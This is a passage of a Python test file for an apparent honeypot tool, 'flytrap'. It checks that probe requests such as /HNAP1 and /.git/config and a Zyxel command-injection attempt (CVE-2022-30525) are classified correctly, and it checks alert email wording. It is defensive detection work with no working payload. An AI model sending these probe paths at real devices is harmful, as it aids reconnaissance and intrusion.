        # what nmap -sC and mass scanners do: probes, not attacks
        self.assertEqual(exploit_signature(self.req("GET", "/HNAP1"))[0], "probe")
        self.assertEqual(exploit_signature(self.req("GET", "/ztp/cgi-bin/handler"))[0], "probe")
        self.assertEqual(exploit_signature(self.req("GET", "/.git/config"))[0], "probe")
        self.assertIsNone(exploit_signature(self.req("GET", "/hp/device/SignIn/Index")))

    def test_probe_is_not_an_attempt_in_alert(self):
        from flytrap.alerting import Incident, render
        tmp = tempfile.mkdtemp()
        try:
            cfg = load_cfg(tmp)
            inc = Incident(src="192.0.2.98", first=1.0, last=2.0)
            inc.add(Event("exploit", "192.0.2.98", dst_ip="192.0.2.246", dst_port=80, persona="hp-laserjet",
                          detail={"severity": "probe", "signature": "D-Link HNAP probe", "method": "GET",
                                  "path": "/HNAP1"}), cfg.alerts)
            subject, text, _, _ = render(inc, cfg, lambda *a: False, "", False, 0)
            self.assertNotIn("EXPLOIT ATTEMPT", subject)
            self.assertIn("vulnerability probe", subject)
            self.assertIn("Vulnerability probes", text)
        finally:
            shutil.rmtree(tmp, ignore_errors=True)

    def test_exploit_reaches_alert(self):
        from flytrap.alerting import Incident, render
        tmp = tempfile.mkdtemp()
        try:
            cfg = load_cfg(tmp)
            inc = Incident(src="192.0.2.99", first=1.0, last=2.0)
            inc.add(Event("exploit", "192.0.2.99", dst_ip="192.0.2.246", dst_port=443, persona="zyxel-usg",
                          detail={"signature": "Zyxel ZTP command injection (CVE-2022-30525)",
                                  "method": "POST", "path": "/ztp/cgi-bin/handler", "body": "<x>"}), cfg.alerts)
            subject, text, html_body, _ = render(inc, cfg, lambda *a: False, "", False, 0)
            self.assertIn("EXPLOIT ATTEMPT", subject)
            self.assertIn("CVE-2022-30525", text)
            self.assertNotIn("<x>", html_body)
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class EgressAndFlushTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.cfg = load_cfg(self.tmp)

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_egress_alert_has_its_own_wording(self):
        from flytrap.alerting import Incident, render
        t0 = time.time()
        inc = Incident(src="appliance-egress", first=t0 - 10, last=t0)
        inc.add(Event("outbound_blocked", "appliance-egress", dst_port=443, service="firewall",
                      detail={"line": "blocked TCP 192.0.2.246 -> 198.51.100.7:443 uid=996"}, ts=t0),
                self.cfg.alerts)
        subject, text, html_body, _ = render(inc, self.cfg, lambda *a: False, "", False, 0)
        self.assertIn("OUTBOUND BLOCKED on", subject)
        self.assertNotIn("Treat the source as suspect", text)
        self.assertNotIn("Port scan", text)
        self.assertIn("198.51.100.7:443", text)
        self.assertIn("What to do", text)
        self.assertNotIn("1970", text)

    def test_shutdown_flush_keeps_real_times(self):
        mailer = FakeMailer()
        agg = Aggregator(self.cfg, mailer)
        t0 = time.time()
        agg.add(Event("connect", "192.0.2.77", dst_ip="192.0.2.246", dst_port=80, ts=t0))
        asyncio.run(agg.tick(now=t0 + 10 ** 6))        # what __main__ does on shutdown
        self.assertEqual(len(mailer.sent), 1)
        text = mailer.sent[0][1]
        self.assertNotIn("1970", text)
        self.assertIn(time.strftime("%Y-%m-%d", time.gmtime(t0)), text)

if __name__ == "__main__":
    unittest.main()
